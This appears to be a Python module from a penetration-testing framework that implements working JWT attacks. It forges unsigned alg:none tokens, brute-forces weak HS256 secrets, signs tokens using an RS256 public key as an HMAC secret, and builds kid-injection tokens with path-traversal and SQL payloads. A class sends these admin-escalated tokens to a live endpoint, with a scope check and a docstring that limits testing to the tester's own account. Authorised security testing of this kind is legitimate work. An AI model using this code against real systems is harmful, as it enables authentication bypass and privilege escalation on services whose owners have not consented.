"""JWT attacks — forging and detection (pure stdlib: hmac/hashlib/base64/json).

Proof ceiling: forge a token for YOUR OWN account (or a benign test claim) and
confirm the server accepts it; never forge another real user's live session or
escalate beyond proving the flaw.

Techniques:
- `alg:none` forgery (unsigned token accepted)
- HS256 weak-secret brute (dictionary) then re-sign with tampered claims
- RS256 -> HS256 algorithm confusion (sign HS256 using the public key as secret)
- `kid` injection candidates (path/SQL payloads in the key id)
- claim tampering (role/sub escalation) once a signing path is found
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from typing import Optional

COMMON_SECRETS = [
    "secret", "password", "changeme", "jwt", "jwtsecret", "key", "admin",
    "123456", "secretkey", "s3cr3t", "token", "private", "test", "dev",
]


def b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def b64url_encode(b) -> str:
    if isinstance(b, str):
        b = b.encode()
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def decode(token: str) -> tuple[dict, dict, str]:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("not a JWT")
    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    sig = parts[2] if len(parts) > 2 else ""
    return header, payload, sig


def _signing_input(header: dict, payload: dict) -> str:
    h = b64url_encode(json.dumps(header, separators=(",", ":")))
    p = b64url_encode(json.dumps(payload, separators=(",", ":")))
    return f"{h}.{p}"


def sign_hs256(header: dict, payload: dict, secret) -> str:
    si = _signing_input(header, payload)
    key = secret.encode() if isinstance(secret, str) else secret
    sig = hmac.new(key, si.encode(), hashlib.sha256).digest()
    return f"{si}.{b64url_encode(sig)}"


def forge_none(token: str, changes: Optional[dict] = None) -> str:
    h, p, _ = decode(token)
    h = {**h, "alg": "none"}
    p = {**p, **(changes or {})}
    return _signing_input(h, p) + "."          # empty signature


def forge_claims_hs256(token: str, secret, changes: dict) -> str:
    h, p, _ = decode(token)
    h = {**h, "alg": "HS256"}
    return sign_hs256(h, {**p, **changes}, secret)


def brute_secret(token: str, wordlist=None) -> Optional[str]:
    h, p, sig = decode(token)
    if h.get("alg", "").upper() != "HS256" or not sig:
        return None
    si = ".".join(token.split(".")[:2])
    for w in (wordlist or COMMON_SECRETS):
        cand = hmac.new(w.encode(), si.encode(), hashlib.sha256).digest()
        if b64url_encode(cand) == sig:
            return w
    return None


def alg_confusion_hs256(token: str, public_key) -> str:
    """RS256 -> HS256: sign HS256 using the server's PUBLIC key as the secret."""
    h, p, _ = decode(token)
    h = {**h, "alg": "HS256"}
    key = public_key if isinstance(public_key, (bytes, bytearray)) else public_key.encode()
    return sign_hs256(h, p, key)


def kid_injection_tokens(token: str, payloads=None) -> list[tuple[str, str]]:
    """Tokens whose `kid` points at an attacker-predictable file/value, signed
    with the empty secret (the classic kid=/dev/null -> empty-key trick)."""
    h, p, _ = decode(token)
    out = []
    for kid in (payloads or ["../../../../dev/null", "/dev/null", "' OR '1'='1"]):
        hh = {**h, "kid": kid, "alg": "HS256"}
        out.append((kid, sign_hs256(hh, p, "")))
    return out


class JWTAttacker:
    """Sends forged tokens at a protected endpoint and reports what's accepted."""

    def __init__(self, engagement, inner_transport, header="Authorization",
                 scheme="Bearer "):
        self.engagement = engagement
        self.inner = inner_transport
        self.header = header
        self.scheme = scheme

    def _accepted(self, url: str, token: str) -> int:
        from engines.evidence import HTTPRequest
        from core.scope import assert_in_scope
        assert_in_scope(self.engagement, url)
        resp = self.inner.send(HTTPRequest("GET", url, {self.header: self.scheme + token}))
        return resp.status_code

    def test(self, url: str, token: str, admin_claim=None, wordlist=None,
             public_key: Optional[str] = None) -> list[dict]:
        admin_claim = admin_claim or {"role": "admin"}
        issues = []

        t_none = forge_none(token, admin_claim)
        if 200 <= self._accepted(url, t_none) < 300:
            issues.append({"technique": "alg-none", "severity": "critical",
                           "detail": "unsigned (alg:none) token accepted with escalated claim",
                           "token": t_none})

        secret = brute_secret(token, wordlist)
        if secret:
            t = forge_claims_hs256(token, secret, admin_claim)
            accepted = 200 <= self._accepted(url, t) < 300
            issues.append({"technique": "weak-secret", "severity": "critical",
                           "detail": f"HS256 secret brute-forced ('{secret}')"
                                     + ("; forged admin token accepted" if accepted else ""),
                           "secret": secret, "token": t if accepted else ""})

        if public_key:
            t = alg_confusion_hs256(token, public_key)
            if 200 <= self._accepted(url, t) < 300:
                issues.append({"technique": "alg-confusion", "severity": "critical",
                               "detail": "RS256->HS256 confusion: token signed with the "
                                         "public key accepted", "token": t})
        return issues
